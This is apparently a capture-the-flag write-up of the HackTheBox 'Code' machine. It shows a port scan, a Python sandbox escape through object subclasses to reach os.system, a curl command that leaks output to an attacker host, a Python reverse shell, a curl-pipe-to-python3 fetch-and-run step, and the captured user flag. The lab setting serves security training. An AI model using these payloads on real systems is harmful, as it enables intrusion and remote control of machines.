---
date: 2025-03-30T21:15:27+08:00
title : 'HackTheBox-Code'
categories:
  - Target Machine
tags:
  - hackthebox
---

```text
$ nmap -Pn -sS -p- 10.10.11.62 -o nmapscan/ports
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.12 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 b5:b9:7c:c4:50:32:95:bc:c2:65:17:df:51:a2:7a:bd (RSA)
|   256 94:b5:25:54:9b:68:af:be:40:e1:1d:a8:6b:85:0d:01 (ECDSA)
|_  256 12:8c:dc:97:ad:86:00:b4:88:e2:29:cf:69:b5:65:96 (ED25519)
5000/tcp open  http    Gunicorn 20.0.4
|_http-title: Python Code Editor
| http-methods:
|_  Supported Methods: HEAD GET OPTIONS
|_http-server-header: gunicorn/20.0.4
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Uptime guess: 37.522 days (since Mon Feb 17 06:49:47 2025)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=261 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

![截图 1](assets/001.png)

```text
> print("".__class__.__base__.__subclasses__())
......

> for index,i in enumerate("".__class__.__base__.__subclasses__()):
>    if "o" + "s." in str(i):
>        print(index, i)
132 <class 'os._wrap_close'>

> print("".__class__.__base__.__subclasses__()[132])
<class 'os._wrap_close'>
```

然后从__globals__就可以得到 os 库

```text
> print("".__class__.__base__.__subclasses__()[132].__init__.__globals__)
{'__name__': 'os', '__doc__': "OS routines for NT or Posix depending on what system we're on.\n\nThis exports:\n - all functions from posix or nt, e.g. unlink, stat, etc.\n - os.path is either posixpath......

func = "".__class__.__base__.__subclasses__()[132].__init__.__globals__["syste"+"m"]
print(func("curl 10.10.16.41:1234/`whoami`"))

$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [10.10.16.41] from (UNKNOWN) [10.10.11.62] 55720
GET /app-production HTTP/1.1
Host: 10.10.16.41:1234
User-Agent: curl/7.68.0
Accept: */*

$ cat 1.py
import socket,subprocess,os,pty
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("10.10.16.41", 1234))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
pty.spawn("bash"

print(func("curl 10.10.16.41/1.py | python3"))

$ pwncat-cs -lp 1234
[09:36:32] Welcome to pwncat 🐈!                                                                                                               __main__.py:164
[09:37:11] received connection from 10.10.11.62:60468                                                                                               bind.py:84
[09:37:18] 10.10.11.62:60468: registered new host w/ db                                                                                         manager.py:957
(local) pwncat$
(remote) app-production@code:/home/app-production/app$ whoami
app-production

(remote) app-production@code:/home/app-production$ cat user.txt
d580e88e93ea6a6225ca2ca24e5ea942
```
